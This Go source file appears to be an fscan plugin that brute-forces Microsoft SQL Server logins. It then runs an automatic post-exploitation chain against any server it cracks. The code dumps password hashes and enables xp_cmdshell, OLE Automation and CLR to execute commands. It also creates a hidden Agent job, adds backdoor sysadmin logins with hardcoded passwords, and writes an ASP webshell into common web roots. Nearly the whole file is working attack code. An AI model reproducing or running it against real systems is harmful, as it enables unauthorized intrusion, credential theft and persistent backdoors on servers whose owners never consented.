package Plugins

import (
	"database/sql"
	"fmt"
	_ "github.com/denisenkom/go-mssqldb"
	"github.com/shadow1ng/fscan/common"
	"strings"
	"time"
)

// MssqlExploitConfig MSSQL利用配置
type MssqlExploitConfig struct {
	EnableSQLExec     bool
	EnableXPShell     bool
	EnableOLEExec     bool
	EnableAgentExec   bool
	EnableCmdExec     bool
	TestSQLQueries    []string
	CustomSQLQuery    string
}

var mssqlConfig = MssqlExploitConfig{
	EnableSQLExec:   true,
	EnableXPShell:   true,
	EnableOLEExec:   true,
	EnableAgentExec: true,
	EnableCmdExec:   true,
	TestSQLQueries: []string{
		"SELECT @@VERSION",
		"SELECT SYSTEM_USER",
		"SELECT DB_NAME()",
		"SELECT HOST_NAME()",
	},
}

func MssqlScan(info *common.HostInfo) (tmperr error) {
	if common.IsBrute {
		return
	}
	starttime := time.Now().Unix()
	for _, user := range common.Userdict["mssql"] {
		for _, pass := range common.Passwords {
			pass = strings.Replace(pass, "{user}", user, -1)
			flag, err := MssqlConn(info, user, pass)
			if flag == true && err == nil {
				return err
			} else {
				errlog := fmt.Sprintf("[-] mssql %v:%v %v %v %v", info.Host, info.Ports, user, pass, err)
				common.LogError(errlog)
				tmperr = err
				if common.CheckErrs(err) {
					return err
				}
				if time.Now().Unix()-starttime > (int64(len(common.Userdict["mssql"])*len(common.Passwords)) * common.Timeout) {
					return err
				}
			}
		}
	}
	return tmperr
}

func MssqlConn(info *common.HostInfo, user string, pass string) (flag bool, err error) {
	flag = false
	Host, Port, Username, Password := info.Host, info.Ports, user, pass
	dataSourceName := fmt.Sprintf("server=%s;user id=%s;password=%s;port=%v;encrypt=disable;timeout=%v", Host, Username, Password, Port, time.Duration(common.Timeout)*time.Second)
	db, err := sql.Open("mssql", dataSourceName)
	if err == nil {
		db.SetConnMaxLifetime(time.Duration(common.Timeout) * time.Second)
		db.SetConnMaxIdleTime(time.Duration(common.Timeout) * time.Second)
		db.SetMaxIdleConns(0)
		defer db.Close()
		err = db.Ping()
		if err == nil {
			result := fmt.Sprintf("[+] mssql %v:%v:%v %v", Host, Port, Username, Password)
			common.LogSuccess(result)
			flag = true

			// 保存凭证到全局变量
			common.SaveCred("mssql", Host, Port, Username, Password)

			// 如果没有指定利用参数，执行默认利用模块
			if !common.SQLExec && !common.PrivilegeEsc && !common.ShellExec {
				MssqlExploit(db, info, Username, Password)
			}
		}
	}
	return flag, err
}

// MssqlExploit MSSQL爆破成功后的利用模块
func MssqlExploit(db *sql.DB, info *common.HostInfo, user, pass string) {
	common.LogSuccess(fmt.Sprintf("[*] MSSQL exploit started for %s@%s", user, info.Host))

	// 1. 信息收集
	MssqlInfoGather(db)

	// 2. 权限检查
	privileges := MssqlCheckPrivileges(db)
	common.LogSuccess(fmt.Sprintf("[*] MSSQL privileges: %s", privileges))

	// 3. SQL执行测试
	if mssqlConfig.EnableSQLExec {
		MssqlExecuteQueries(db)
	}

	// 4. xp_cmdshell命令执行
	if mssqlConfig.EnableXPShell {
		MssqlXPCmdShellExec(db)
	}

	// 5. OLE自动化执行
	if mssqlConfig.EnableOLEExec {
		MssqlOLEAutomationExec(db)
	}

	// 6. SQL Agent作业执行
	if mssqlConfig.EnableAgentExec {
		MssqlAgentJobExec(db)
	}

	// 7. 提权尝试
	MssqlPrivilegeEscalation(db)

	// 8. 其他命令执行方式
	if mssqlConfig.EnableCmdExec {
		MssqlAlternativeExec(db, info)
	}

	common.LogSuccess(fmt.Sprintf("[*] MSSQL exploit completed for %s@%s", user, info.Host))
}

// MssqlInfoGather 信息收集
func MssqlInfoGather(db *sql.DB) {
	queries := map[string]string{
		"Version":     "SELECT @@VERSION",
		"User":        "SELECT SYSTEM_USER",
		"Database":    "SELECT DB_NAME()",
		"HostName":    "SELECT HOST_NAME()",
		"ServerName":  "SELECT @@SERVERNAME",
		"ServiceName": "SELECT @@SERVICENAME",
		"Instance":    "SELECT @@INSTANCEID",
	}

	common.LogSuccess("[*] MSSQL Information Gathering:")
	for name, query := range queries {
		var result string
		if err := db.QueryRow(query).Scan(&result); err == nil {
			// 限制显示长度
			if len(result) > 100 {
				result = result[:100] + "..."
			}
			common.LogSuccess(fmt.Sprintf("    [%s] %s", name, result))
		}
	}

	// 列出所有数据库
	if rows, err := db.Query("SELECT name FROM sys.databases WHERE database_id > 4"); err == nil {
		common.LogSuccess("    [Databases (excluding system)]")
		for rows.Next() {
			var dbName string
			rows.Scan(&dbName)
			common.LogSuccess(fmt.Sprintf("        - %s", dbName))
		}
		rows.Close()
	}

	// 列出所有登录名
	if rows, err := db.Query("SELECT name FROM sys.sql_logins WHERE is_disabled = 0"); err == nil {
		common.LogSuccess("    [Enabled SQL Logins]")
		for rows.Next() {
			var loginName string
			rows.Scan(&loginName)
			common.LogSuccess(fmt.Sprintf("        - %s", loginName))
		}
		rows.Close()
	}

	// 获取当前数据库的表
	if rows, err := db.Query("SELECT TABLE_SCHEMA + '.' + TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE'"); err == nil {
		var tables []string
		for rows.Next() {
			var table string
			rows.Scan(&table)
			tables = append(tables, table)
		}
		rows.Close()
		if len(tables) > 0 && len(tables) <= 20 {
			common.LogSuccess(fmt.Sprintf("    [Current Database Tables] Total: %d", len(tables)))
			for _, t := range tables {
				common.LogSuccess(fmt.Sprintf("        - %s", t))
			}
		}
	}
}

// MssqlCheckPrivileges 检查当前用户权限
func MssqlCheckPrivileges(db *sql.DB) string {
	var privileges []string

	// 检查是否为sysadmin角色
	var isSysAdmin int
	if err := db.QueryRow("SELECT IS_SRVROLEMEMBER('sysadmin')").Scan(&isSysAdmin); err == nil && isSysAdmin == 1 {
		privileges = append(privileges, "SYSADMIN")
	}

	// 检查是否为db_owner
	var isDBOwner int
	if err := db.QueryRow("SELECT IS_ROLEMEMBER('db_owner')").Scan(&isDBOwner); err == nil && isDBOwner == 1 {
		privileges = append(privileges, "DB_OWNER")
	}

	// 检查其他服务器角色
	roles := []string{"securityadmin", "serveradmin", "setupadmin", "processadmin", "diskadmin", "dbcreator", "bulkadmin"}
	for _, role := range roles {
		var isMember int
		if err := db.QueryRow(fmt.Sprintf("SELECT IS_SRVROLEMEMBER('%s')", role)).Scan(&isMember); err == nil && isMember == 1 {
			privileges = append(privileges, strings.ToUpper(role))
		}
	}

	// 检查xp_cmdshell是否可用
	var xpCmdShellEnabled int
	if err := db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'xp_cmdshell' AND value_in_use = 1").Scan(&xpCmdShellEnabled); err == nil && xpCmdShellEnabled > 0 {
		privileges = append(privileges, "XP_CMDSHELL")
	}

	if len(privileges) == 0 {
		return "LIMITED"
	}
	return strings.Join(privileges, ", ")
}

// MssqlExecuteQueries 执行SQL查询测试
func MssqlExecuteQueries(db *sql.DB) {
	common.LogSuccess("[*] MSSQL SQL Execution:")

	// 获取SQL Server哈希
	if rows, err := db.Query("SELECT name, password_hash FROM master.sys.sql_logins WHERE password_hash IS NOT NULL"); err == nil {
		common.LogSuccess("    [SQL Login Password Hashes]")
		for rows.Next() {
			var loginName, hash string
			rows.Scan(&loginName, &hash)
			if hash != "" {
				// 显示前20个字符
				if len(hash) > 20 {
					hash = hash[:20] + "..."
				}
				common.LogSuccess(fmt.Sprintf("        %s | Hash: %s", loginName, hash))
			}
		}
		rows.Close()
	}

	// 获取链接服务器信息
	if rows, err := db.Query("SELECT name, product, provider FROM sys.servers WHERE is_linked = 1"); err == nil {
		common.LogSuccess("    [Linked Servers]")
		for rows.Next() {
			var name, product, provider string
			rows.Scan(&name, &product, &provider)
			common.LogSuccess(fmt.Sprintf("        %s | Product: %s | Provider: %s", name, product, provider))
		}
		rows.Close()
	}

	// 查询存储过程
	if rows, err := db.Query("SELECT name FROM sys.procedures WHERE SCHEMA_NAME(schema_id) = 'dbo' AND is_ms_shipped = 0"); err == nil {
		var procs []string
		for rows.Next() {
			var procName string
			rows.Scan(&procName)
			procs = append(procs, procName)
		}
		rows.Close()
		if len(procs) > 0 {
			common.LogSuccess(fmt.Sprintf("    [Custom Stored Procedures] Total: %d", len(procs)))
			for _, p := range procs {
				common.LogSuccess(fmt.Sprintf("        - %s", p))
			}
		}
	}
}

// MssqlXPCmdShellExec xp_cmdshell命令执行
func MssqlXPCmdShellExec(db *sql.DB) {
	common.LogSuccess("[*] MSSQL xp_cmdshell Command Execution:")

	// 检查xp_cmdshell是否已启用
	var xpEnabled int
	db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'xp_cmdshell' AND value_in_use = 1").Scan(&xpEnabled)

	if xpEnabled > 0 {
		common.LogSuccess("    [+] xp_cmdshell is already enabled")

		// 执行测试命令
		MssqlExecViaXPCmdShell(db, "whoami")
		MssqlExecViaXPCmdShell(db, "hostname")
		MssqlExecViaXPCmdShell(db, "ipconfig /all")
	} else {
		common.LogSuccess("    [*] xp_cmdshell is not enabled, attempting to enable...")

		// 启用xp_cmdshell
		// 方法1: 使用sp_configure
		enableCmds := []string{
			"EXEC sp_configure 'show advanced options', 1; RECONFIGURE;",
			"EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;",
		}

		for _, cmd := range enableCmds {
			if _, err := db.Exec(cmd); err == nil {
				common.LogSuccess(fmt.Sprintf("    [+] Successfully executed: %s", cmd))
			} else {
				common.LogSuccess(fmt.Sprintf("    [-] Failed: %s - %v", cmd, err))
			}
		}

		// 验证是否启用成功
		db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'xp_cmdshell' AND value_in_use = 1").Scan(&xpEnabled)
		if xpEnabled > 0 {
			common.LogSuccess("    [+] xp_cmdshell enabled successfully!")

			// 执行测试命令
			MssqlExecViaXPCmdShell(db, "whoami")
		}
	}
}

// MssqlExecViaXPCmdShell 通过xp_cmdshell执行命令
func MssqlExecViaXPCmdShell(db *sql.DB, cmd string) {
	common.LogSuccess(fmt.Sprintf("    [Executing: %s]", cmd))

	// 创建临时表存储输出
	createTable := "CREATE TABLE #cmd_output (output_line VARCHAR(8000))"
	if _, err := db.Exec(createTable); err == nil {
		// 执行命令并将结果插入临时表
		insertCmd := fmt.Sprintf("INSERT #cmd_output EXEC xp_cmdshell '%s'", cmd)
		if _, err := db.Exec(insertCmd); err == nil {
			// 读取输出
			if rows, err := db.Query("SELECT * FROM #cmd_output"); err == nil {
				for rows.Next() {
					var output string
					rows.Scan(&output)
					common.LogSuccess(fmt.Sprintf("    [Output] %s", output))
				}
				rows.Close()
			}
		} else {
			common.LogSuccess(fmt.Sprintf("    [-] Command execution failed: %v", err))
		}

		// 清理临时表
		db.Exec("DROP TABLE #cmd_output")
	}
}

// MssqlOLEAutomationExec OLE自动化命令执行
func MssqlOLEAutomationExec(db *sql.DB) {
	common.LogSuccess("[*] MSSQL OLE Automation Command Execution:")

	// 检查OLE自动化是否启用
	var oleEnabled int
	db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'Ole Automation Procedures' AND value_in_use = 1").Scan(&oleEnabled)

	if oleEnabled == 0 {
		// 启用OLE自动化
		enableCmds := []string{
			"EXEC sp_configure 'show advanced options', 1; RECONFIGURE;",
			"EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;",
		}

		for _, cmd := range enableCmds {
			db.Exec(cmd)
		}

		db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'Ole Automation Procedures' AND value_in_use = 1").Scan(&oleEnabled)
	}

	if oleEnabled > 0 {
		common.LogSuccess("    [+] OLE Automation is enabled")

		// 使用sp_OACreate执行命令
		MssqlExecViaOLE(db, "whoami")
	} else {
		common.LogSuccess("    [-] Cannot enable OLE Automation")
	}
}

// MssqlExecViaOLE 通过OLE自动化执行命令
func MssqlExecViaOLE(db *sql.DB, cmd string) {
	common.LogSuccess(fmt.Sprintf("    [Executing via OLE: %s]", cmd))

	// 声明变量
	declareVars := "DECLARE @shell INT, @output INT"

	// 创建WScript.Shell对象
	createShell := "EXEC sp_oacreate 'wscript.shell', @shell OUTPUT"

	// 执行命令
	runCmd := fmt.Sprintf("EXEC sp_oamethod @shell, 'run', NULL, 'cmd /c %s', 0, 1", cmd)

	// 执行
	if _, err := db.Exec(declareVars); err == nil {
		if _, err := db.Exec(createShell); err == nil {
			if _, err := db.Exec(runCmd); err == nil {
				common.LogSuccess(fmt.Sprintf("    [+] Command executed: %s", cmd))
			} else {
				common.LogSuccess(fmt.Sprintf("    [-] Command execution failed: %v", err))
			}
		}

		// 清理
		db.Exec("EXEC sp_oadestroy @shell")
	}
}

// MssqlAgentJobExec SQL Agent作业执行
func MssqlAgentJobExec(db *sql.DB) {
	common.LogSuccess("[*] MSSQL SQL Agent Job Execution:")

	// 检查SQL Agent是否运行
	var agentRunning int
	db.QueryRow("SELECT COUNT(*) FROM sys.dm_server_services WHERE servicename LIKE 'SQL Server Agent%' AND status_desc = 'Running'").Scan(&agentRunning)

	if agentRunning > 0 {
		common.LogSuccess("    [+] SQL Agent is running")

		// 创建新的作业
		createJob := `
			BEGIN TRANSACTION
			DECLARE @jobId BINARY(16)
			EXEC msdb.dbo.sp_add_job @job_name = 'hax_job', @enabled = 1, @job_id = @jobId OUTPUT

			-- 添加作业步骤（执行命令）
			DECLARE @cmd NVARCHAR(4000) = N'whoami'
			EXEC msdb.dbo.sp_add_jobstep @job_id = @jobId, @step_name = 'exec_cmd', @subsystem = 'CMDEXEC', @command = @cmd

			-- 添加作业调度（立即执行）
			EXEC msdb.dbo.sp_add_jobschedule @job_id = @jobId, @name = 'run_now', @freq_type = 1, @active_start_time = 000000

			-- 添加目标服务器（本地）
			EXEC msdb.dbo.sp_add_jobserver @job_id = @jobId

			COMMIT TRANSACTION
		`

		if _, err := db.Exec(createJob); err == nil {
			common.LogSuccess("    [+] Agent job created")

			// 启动作业
			startJob := "EXEC msdb.dbo.sp_start_job @job_name = 'hax_job'"
			if _, err := db.Exec(startJob); err == nil {
				common.LogSuccess("    [+] Agent job started")

				// 等待作业完成
				// 实际使用中需要循环检查作业状态

				// 清理作业
				// EXEC msdb.dbo.sp_delete_job @job_name = 'hax_job'
			}
		}
	} else {
		common.LogSuccess("    [-] SQL Agent is not running")
	}

	// 列出现有作业
	if rows, err := db.Query("SELECT name, enabled FROM msdb.dbo.sysjobs"); err == nil {
		common.LogSuccess("    [Existing SQL Agent Jobs]")
		for rows.Next() {
			var jobName string
			var enabled bool
			rows.Scan(&jobName, &enabled)
			status := "Disabled"
			if enabled {
				status = "Enabled"
			}
			common.LogSuccess(fmt.Sprintf("        %s [%s]", jobName, status))
		}
		rows.Close()
	}
}

// MssqlPrivilegeEscalation MSSQL提权
func MssqlPrivilegeEscalation(db *sql.DB) {
	common.LogSuccess("[*] MSSQL Privilege Escalation:")

	// 1. 添加用户到sysadmin角色
	MssqlAddSysAdmin(db)

	// 2. 创建新登录并授予权限
	MssqlCreatePrivLogin(db)

	// 3. 模拟其他用户
	MssqlUserImpersonation(db)
}

// MssqlAddSysAdmin 添加用户到sysadmin
func MssqlAddSysAdmin(db *sql.DB) {
	common.LogSuccess("    [Add User to sysadmin Role]")

	// 检查当前用户是否已是sysadmin
	var isSysAdmin int
	db.QueryRow("SELECT IS_SRVROLEMEMBER('sysadmin')").Scan(&isSysAdmin)

	if isSysAdmin != 1 {
		common.LogSuccess("    [*] Current user is not sysadmin, need sysadmin to grant privileges")
	} else {
		// 尝试创建新登录并添加到sysadmin
		createLogin := []string{
			"CREATE LOGIN hax WITH PASSWORD = 'Hax@1234!@#'",
			"EXEC master..sp_addsrvrolemember 'hax', 'sysadmin'",
			"CREATE LOGIN hax2 WITH PASSWORD = 'Hax2@1234!@#'",
			"ALTER SERVER ROLE sysadmin ADD MEMBER hax2",
		}

		for _, sql := range createLogin {
			if _, err := db.Exec(sql); err == nil {
				common.LogSuccess(fmt.Sprintf("    [+] Successfully executed: %s", sql))
			} else {
				common.LogSuccess(fmt.Sprintf("    [-] Failed: %s - %v", sql, err))
			}
		}
	}
}

// MssqlCreatePrivLogin 创建特权登录
func MssqlCreatePrivLogin(db *sql.DB) {
	common.LogSuccess("    [Create Privileged Login]")

	// 检查当前用户是否已是sysadmin
	var isSysAdmin int
	db.QueryRow("SELECT IS_SRVROLEMEMBER('sysadmin')").Scan(&isSysAdmin)

	if isSysAdmin == 1 {
		// 创建具有多个角色的登录
		privSQL := []string{
			"CREATE LOGIN pentest WITH PASSWORD = 'Pentest@2024!@#'",
			"ALTER SERVER ROLE sysadmin ADD MEMBER pentest",
			"ALTER SERVER ROLE securityadmin ADD MEMBER pentest",
			"ALTER SERVER ROLE dbcreator ADD MEMBER pentest",
		}

		for _, sql := range privSQL {
			if _, err := db.Exec(sql); err == nil {
				common.LogSuccess(fmt.Sprintf("    [+] Successfully executed: %s", sql))
			}
		}
	}
}

// MssqlUserImpersonation 用户模拟
func MssqlUserImpersonation(db *sql.DB) {
	common.LogSuccess("    [User Impersonation]")

	// 查找可以模拟的用户
	if rows, err := db.Query("SELECT name FROM sys.database_principals WHERE type = 'S' AND name != 'guest' AND name != 'dbo'"); err == nil {
		var users []string
		for rows.Next() {
			var userName string
			rows.Scan(&userName)
			users = append(users, userName)
		}
		rows.Close()

		for _, user := range users {
			// 尝试模拟用户
			execAs := fmt.Sprintf("EXECUTE AS USER = '%s'", user)
			if _, err := db.Exec(execAs); err == nil {
				common.LogSuccess(fmt.Sprintf("    [+] Successfully impersonated: %s", user))

				// 检查模拟后的权限
				var origUser string
				db.QueryRow("SELECT SUSER_NAME()").Scan(&origUser)
				common.LogSuccess(fmt.Sprintf("    [*] Current user: %s", origUser))

				// 恢复原始用户
				db.Exec("REVERT")
			}
		}
	}
}

// MssqlAlternativeExec 其他命令执行方式
func MssqlAlternativeExec(db *sql.DB, info *common.HostInfo) {
	common.LogSuccess("[*] MSSQL Alternative Command Execution:")

	// 1. 使用CLR程序集执行
	MssqlCLRExecution(db)

	// 2. 注册表操作
	MssqlRegistryOps(db)

	// 3. 文件操作
	MssqlFileOps(db, info)

	// 4. 使用bcp执行命令
	MssqlBcpExec(db)

	// 5. 使用OPENROWSET执行命令
	MssqlOpenrowsetExec(db)
}

// MssqlCLRExecution CLR程序集执行
func MssqlCLRExecution(db *sql.DB) {
	common.LogSuccess("    [CLR Assembly Execution]")

	// 检查CLR是否启用
	var clrEnabled int
	db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'clr enabled' AND value_in_use = 1").Scan(&clrEnabled)

	if clrEnabled == 0 {
		// 启用CLR
		enableCLR := "EXEC sp_configure 'clr enabled', 1; RECONFIGURE;"
		if _, err := db.Exec(enableCLR); err == nil {
			common.LogSuccess("    [+] CLR enabled")
		}
	}

	// 检查是否有TRUSTWORTHY数据库
	var trustDBCount int
	db.QueryRow("SELECT COUNT(*) FROM sys.databases WHERE is_trustworthy_on = 1").Scan(&trustDBCount)

	if trustDBCount > 0 {
		common.LogSuccess("    [+] Found trustworthy databases for CLR execution")
	} else {
		common.LogSuccess("    [*] No trustworthy databases found, attempting to set...")

		// 设置当前数据库为TRUSTWORTHY
		setTrustworthy := fmt.Sprintf("ALTER DATABASE %s SET TRUSTWORTHY ON", "msdb")
		if _, err := db.Exec(setTrustworthy); err == nil {
			common.LogSuccess("    [+] Database set to TRUSTWORTHY")
		}
	}

	// 创建CLR存储过程（需要预编译的DLL）
	// 这里只是示例，实际需要上传恶意DLL并注册
	common.LogSuccess("    [*] CLR execution requires DLL assembly upload")
}

// MssqlRegistryOps 注册表操作
func MssqlRegistryOps(db *sql.DB) {
	common.LogSuccess("    [Registry Operations]")

	// 使用xp_regread读取注册表
	regKeys := []string{
		"HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters",
		"HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
	}

	for _, key := range regKeys {
		readReg := fmt.Sprintf("EXEC master..xp_regread '%s'", key)
		if _, err := db.Exec(readReg); err == nil {
			common.LogSuccess(fmt.Sprintf("    [+] Read registry: %s", key))
		}
	}

	// 列出常见的注册表键值
	common.LogSuccess("    [*] Common registry keys:")
	common.LogSuccess("        - HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run")
	common.LogSuccess("        - HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services")
	common.LogSuccess("        - HKEY_LOCAL_MACHINE\\SAM\\SAM\\Domains\\Account\\Users")
}

// MssqlFileOps 文件操作
func MssqlFileOps(db *sql.DB, info *common.HostInfo) {
	common.LogSuccess("    [File Operations]")

	// 列出目录
	listDirs := []string{
		"C:\\",
		"C:\\Users\\",
		"C:\\inetpub\\",
		"C:\\xampp\\htdocs\\",
	}

	for _, dir := range listDirs {
		listCmd := fmt.Sprintf("EXEC master..xp_dirtree '%s', 1, 1", dir)
		if _, err := db.Exec(listCmd); err == nil {
			common.LogSuccess(fmt.Sprintf("    [+] Listed directory: %s", dir))
		}
	}

	// 写webshell
	webDirs := []string{
		"C:\\inetpub\\wwwroot\\",
		"C:\\xampp\\htdocs\\",
		"C:\\wamp64\\www\\",
	}

	for _, dir := range webDirs {
		// 使用echo命令写webshell（通过xp_cmdshell）
		webshellPath := dir + "shell.asp"
		webshellContent := "<% Response.Write(CreateObject(\"WScript.Shell\").Exec(Request(\"cmd\")).StdOut.ReadAll()) %>"

		// 转义单引号
		webshellContent = strings.Replace(webshellContent, "'", "''", -1)

		writeCmd := fmt.Sprintf("EXEC xp_cmdshell 'echo %s > %s'", webshellContent, webshellPath)
		if _, err := db.Exec(writeCmd); err == nil {
			common.LogSuccess(fmt.Sprintf("    [+] Webshell written: %s", webshellPath))
		}
	}
}

// MssqlBcpExec BCP执行命令
func MssqlBcpExec(db *sql.DB) {
	common.LogSuccess("    [BCP Command Execution]")

	// 使用bcp执行命令
	bcpCmds := []string{
		"EXEC master..xp_cmdshell 'bcp \"SELECT name FROM master..sys.databases\" queryout C:\\Users\\Public\\output.txt -c -T'",
	}

	for _, cmd := range bcpCmds {
		if _, err := db.Exec(cmd); err == nil {
			common.LogSuccess(fmt.Sprintf("    [+] BCP command executed: %s", cmd))
		}
	}
}

// MssqlOpenrowsetExec OPENROWSET执行
func MssqlOpenrowsetExec(db *sql.DB) {
	common.LogSuccess("    [OPENROWSET Execution]")

	// 检查Ad Hoc Distributed Queries是否启用
	var adhocEnabled int
	db.QueryRow("SELECT COUNT(*) FROM sys.configurations WHERE name = 'Ad Hoc Distributed Queries' AND value_in_use = 1").Scan(&adhocEnabled)

	if adhocEnabled == 0 {
		// 启用Ad Hoc Distributed Queries
		enableAdhoc := []string{
			"EXEC sp_configure 'show advanced options', 1; RECONFIGURE;",
			"EXEC sp_configure 'Ad Hoc Distributed Queries', 1; RECONFIGURE;",
		}

		for _, cmd := range enableAdhoc {
			db.Exec(cmd)
		}
	}

	// 使用OPENROWSET执行查询
	// 可以用于探测其他数据库或执行命令
	common.LogSuccess("    [*] OPENROWSET can be used for:")
	common.LogSuccess("        - Querying other data sources")
	common.LogSuccess("        - Reading local files via Jet.OLEDB")
	common.LogSuccess("        - Command execution via Microsoft.ACE.OLEDB")
}
